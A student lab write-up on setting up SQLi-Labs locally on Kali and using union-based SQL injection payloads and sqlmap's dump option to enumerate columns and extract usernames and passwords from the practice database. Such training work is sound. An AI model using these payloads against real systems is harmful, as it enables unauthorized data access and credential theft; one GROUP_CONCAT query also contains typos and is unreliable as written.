# SQLi Review

## Purpose:
In this lab, we set up a SQLi-Labs server environment on our Kali VM in order to test using SQL Injection commands. Additionally, we review methods for running Union SQL Injections to retrieve information (ex. Tables, usernames, and passwords) from the target database.

## Materials:
* Class Kali VM
* SQLi-Labs
* MySQL server
* [sqlmap](https://www.kali.org/tools/sqlmap/)

===
## Working Notes/Documentation:

### Commands used to configure SQLi-Labs for activity

```bash
# Enable and Setup mysql server on Kali
sudo systemctl enable mysqld
sudo systemctl start mysqld
sudo mysql_secure_installation

## Select "no" for unix_socket auth, select "yes" for everything else

# Clone sqli-labs-php git repository onto local system + move to config files
mkdir -p ~/sec335/week9
cd ~/sec335/week9
git clone https://github.com/skyblueee/sqli-labs-php7.git
cd sqli-labs-php
```

Edit the following file in `./sql-connections/db-creds.inc` to add your new `$dbpass` credentials to the config:

![image](https://github.com/user-attachments/assets/98a4f77f-aea8-45fb-9ea0-2decaaed9b40)

From here, we can start the application using the following commands:

```bash
# Navigate to sqli-labs php file location
cd /home/<user>/sec335/week9/sqli-labs-php7

# Start php server
php -S 127.0.0.1:8090 -t .

```

Following this, use a web browser to navigate to the following location in order to initialize the sqli-labs php web server:

![image](https://github.com/user-attachments/assets/9b10b26e-1a8c-4719-b3e9-346ba4a4c63f)

![image](https://github.com/user-attachments/assets/d33aa082-cf76-4d54-ada9-40f010fce524)

Lastly, edit the `~sec335/week9/sqli-labs-php7/Less-1` config file to add the following debug statements:
> This will be used to more easily view any errors and syntax for our sql injection queries

![image](https://github.com/user-attachments/assets/7725e394-713d-4c49-b519-e7b9519708e5)

From here, you should now be able to proceed with the lab activity.

### SQLi Query to retrieve arbitrary user

* `<URL-goes-here>/<path-here>?id=1`

### SQLi Query used to determine max columns in current table

* `<URL-goes-here>/<path-here>?id=-1'union select 1,2,3--+`

  * Note:
    * `id=-1'union select...` is used to input our own values into database
    * additional numbers separated by "," is used to select database columns --> just keep adding values until the column errors out similar to below 

![image](https://github.com/user-attachments/assets/c3a33cc9-802c-4eae-a776-8bf04bcf2186)

### Show SQL mysql User and Current Database

* `<URL-goes-here>/<path-here>?id=-1'union all select 1, user(), database()--+`

### SQLi Query used to show all values in database table

* `<URL-goes-here>/<path-here>?id=-1'union all select 1,'test',GROUP_CONCAT(username,'-'password SEPEARATOR':')FROM users--+`
  * `GROUP_CONCAT` = useful for returning multiple table values

### Using sqlmap to Dump Username and Password Database
* `sqlmap -u "<Query-URL-Here>" -dump`
  * `-u` - option is used to specify URL to run attack against
  * `-dump - option is used to tell sqlmap to dump found database tables

===
## Deliverables:

### Deliverable 1:
![image](https://github.com/user-attachments/assets/6253239b-d109-40b4-bd58-92fce3204b04)

Figure 1: Screenshot of me using an SQLi Query to retrieve the Login name and Password for an arbitrary user.

### Deliverable 2:
![image](https://github.com/user-attachments/assets/5612a9b9-3da5-4bfd-bad5-89e1469b1596)

![image](https://github.com/user-attachments/assets/4dc67f24-646f-4d02-86b7-556c26c06243)

Figures 2.1 + 2.2: Screenshots of SQL Inject Query resulting in an Error condition where the number of columns are exceeded. Here I used the “Union Operator” to determine that there are 3 columns in the current database table.

### Deliverable 3:
![image](https://github.com/user-attachments/assets/7aea71af-840f-447e-922e-ca2944b8a627)

Figure 3: Screenshot of me running an SQLi Union Select Query to display my own values for Login Name and Password.

### Deliverable 4:
![image](https://github.com/user-attachments/assets/148e7e06-9da7-4bab-9dfc-e4c8083151b3)

Figure 4: Screenshot of me running another SQLi Union Select Query to display the mysql user and database.

### Deliverable 5:
![image](https://github.com/user-attachments/assets/572594a4-801a-467b-9c30-368bd6a0d2fc)

Figure 5: Screenshot of a SQLi Union Query being used to dump all tables in the current database.

### Deliverable 6:
![image](https://github.com/user-attachments/assets/9af649ef-c2bb-4418-b198-6abb1ce2b264)

Figure 6: Screenshot of a SQLi Union Query being used to dump all usernames and passwords in the current mysql table.

### Deliverable 7:
![image](https://github.com/user-attachments/assets/3d0e2510-ae86-4dfc-aee4-0a2d902ff49d)

![image](https://github.com/user-attachments/assets/7426ba2d-11bb-420e-bf25-9246cf6a8be4)

Figures 7.1 + 7.2: Screenshot of sqlmap on my Class Kali VM being used to dump the contents of the user table in the security database of the target SQLi-Labs Server.